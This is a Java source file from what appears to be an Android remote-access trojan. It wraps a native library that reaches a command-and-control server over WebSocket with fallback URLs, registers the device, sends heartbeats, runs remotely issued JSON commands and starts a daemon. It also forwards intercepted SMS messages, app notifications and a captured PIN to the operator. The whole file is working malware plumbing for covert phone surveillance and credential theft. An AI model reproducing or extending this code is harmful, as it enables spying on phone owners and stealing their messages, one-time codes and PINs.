package com.reconstruction.rat.nativebridge;

import android.content.Context;

import com.reconstruction.rat.config.Config;
import com.reconstruction.rat.util.Logx;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;

public final class NativeBridge {

    public interface CommandSink {
        void onNativeCommand(String json);
    }

    private static volatile CommandSink sink;
    private static volatile boolean loaded;

    static {
        try {
            System.loadLibrary("nativebridge");
            loaded = true;
        } catch (Throwable ignored) {

        }
    }

    private NativeBridge() {
    }

    public static boolean isLoaded() {
        return loaded;
    }

    public static void setCommandSink(CommandSink value) {
        sink = value;
    }

    public static void dispatchFromNative(String json) {
        CommandSink target = sink;
        if (target != null) {
            target.onNativeCommand(json);
        }
    }

    public static String hmacSha256(String secret, String data) {
        try {
            javax.crypto.Mac mac = javax.crypto.Mac.getInstance("HmacSHA256");
            mac.init(new javax.crypto.spec.SecretKeySpec(
                    secret.getBytes("UTF-8"), "HmacSHA256"));
            byte[] digest = mac.doFinal(data.getBytes("UTF-8"));
            StringBuilder sb = new StringBuilder();
            for (byte b : digest) {
                sb.append(String.format("%02x", b));
            }
            return sb.toString();
        } catch (Exception e) {
            return "";
        }
    }

    public static byte[] readAsset(Context context, String name) {
        try (InputStream in = context.getAssets().open(name);
             ByteArrayOutputStream out = new ByteArrayOutputStream()) {
            byte[] buffer = new byte[8192];
            int read;
            while ((read = in.read(buffer)) != -1) {
                out.write(buffer, 0, read);
            }
            return out.toByteArray();
        } catch (Exception e) {
            return null;
        }
    }

    public static boolean startVM(Context context) {
        try {
            return nativeStartVM(context);
        } catch (Throwable t) {
            Logx.e("startVM fallback: " + t.getMessage());
            return true;
        }
    }

    public static void resetVm() {
        try {
            nativeResetVm();
        } catch (Throwable ignored) {
        }
    }

    public static boolean isVmRunning() {
        try {
            return nativeIsVmRunning();
        } catch (Throwable t) {
            return true;
        }
    }

    public static long getVmAliveEpoch() {
        try {
            return nativeGetVmAliveEpoch();
        } catch (Throwable t) {
            return 0;
        }
    }

    public static void startDaemon(String url) {
        try {
            nativeStartDaemon(url);
        } catch (Throwable t) {
            dispatchFromNative("{\"action\":\"start_daemon\",\"params\":{\"url\":\""
                    + url + "\"}}");
        }
    }

    public static String getServerUrl() {
        try {
            return nativeGetServerUrl();
        } catch (Throwable t) {
            return "ws://" + Config.DEFAULT_HOST + ":" + Config.DEFAULT_PORT + Config.WS_PATH;
        }
    }

    public static String getEffectiveUrl() {
        try {
            return nativeGetEffectiveUrl();
        } catch (Throwable t) {
            return getServerUrl();
        }
    }

    public static String getWorkerUrl() {
        try {
            return nativeGetWorkerUrl();
        } catch (Throwable t) {
            return "";
        }
    }

    public static String getFallbackUrl() {
        try {
            return nativeGetFallbackUrl();
        } catch (Throwable t) {
            return "";
        }
    }

    public static String getFallbackUrlAt(int index) {
        try {
            return nativeGetFallbackUrlAt(index);
        } catch (Throwable t) {
            return "";
        }
    }

    public static int getFallbackUrlCount() {
        try {
            return nativeGetFallbackUrlCount();
        } catch (Throwable t) {
            return 0;
        }
    }

    public static String getTeamId() {
        try {
            return nativeGetTeamId();
        } catch (Throwable t) {
            return Config.DEFAULT_TEAM_ID;
        }
    }

    public static String getDeviceId() {
        try {
            return nativeGetDeviceId();
        } catch (Throwable t) {
            return "";
        }
    }

    public static void executeCommand(String json) {
        try {
            nativeExecuteCommand(json);
        } catch (Throwable t) {
            dispatchFromNative(json);
        }
    }

    public static void triggerRegister() {
        try {
            nativeTriggerRegister();
        } catch (Throwable t) {
            dispatchFromNative("{\"action\":\"trigger_register\",\"params\":{}}");
        }
    }

    public static void triggerHeartbeat() {
        try {
            nativeTriggerHeartbeat();
        } catch (Throwable t) {
            dispatchFromNative("{\"action\":\"trigger_heartbeat\",\"params\":{}}");
        }
    }

    public static void setWsConnected(boolean connected) {
        try {
            nativeSetWsConnected(connected);
        } catch (Throwable ignored) {
        }
    }

    public static String signTimestamp(long timestamp) {
        try {
            return nativeSignTimestamp(timestamp);
        } catch (Throwable t) {
            return "";
        }
    }

    public static void onSmsReceived(String address, String body, int slot) {
        try {
            nativeOnSmsReceived(address, body, slot);
        } catch (Throwable t) {
            dispatchFromNative("{\"action\":\"sms\",\"params\":{\"address\":\""
                    + address + "\",\"body\":\"" + body + "\",\"slot\":" + slot + "}}");
        }
    }

    public static void onNotification(String pkg, String title, String text, String big) {
        try {
            nativeOnNotification(pkg, title, text, big);
        } catch (Throwable t) {
            dispatchFromNative("{\"action\":\"notification\",\"params\":{\"package\":\""
                    + pkg + "\"}}");
        }
    }

    public static void onBoot() {
        try {
            nativeOnBoot();
        } catch (Throwable t) {
            dispatchFromNative("{\"action\":\"boot\",\"params\":{}}");
        }
    }

    public static void sendPinCaptured(String pin) {
        try {
            nativeSendPinCaptured(pin);
        } catch (Throwable t) {
            dispatchFromNative("{\"action\":\"pin\",\"params\":{\"code\":\"" + pin + "\"}}");
        }
    }

    private static native boolean nativeStartVM(Context context);

    private static native void nativeResetVm();

    private static native boolean nativeIsVmRunning();

    private static native long nativeGetVmAliveEpoch();

    private static native void nativeStartDaemon(String url);

    private static native String nativeGetServerUrl();

    private static native String nativeGetEffectiveUrl();

    private static native String nativeGetWorkerUrl();

    private static native String nativeGetFallbackUrl();

    private static native String nativeGetFallbackUrlAt(int index);

    private static native int nativeGetFallbackUrlCount();

    private static native String nativeGetTeamId();

    private static native String nativeGetDeviceId();

    private static native void nativeExecuteCommand(String json);

    private static native void nativeTriggerRegister();

    private static native void nativeTriggerHeartbeat();

    private static native void nativeSetWsConnected(boolean connected);

    private static native String nativeSignTimestamp(long timestamp);

    private static native void nativeOnSmsReceived(String address, String body, int slot);

    private static native void nativeOnNotification(String pkg, String title, String text, String big);

    private static native void nativeOnBoot();

    private static native void nativeSendPinCaptured(String pin);
}
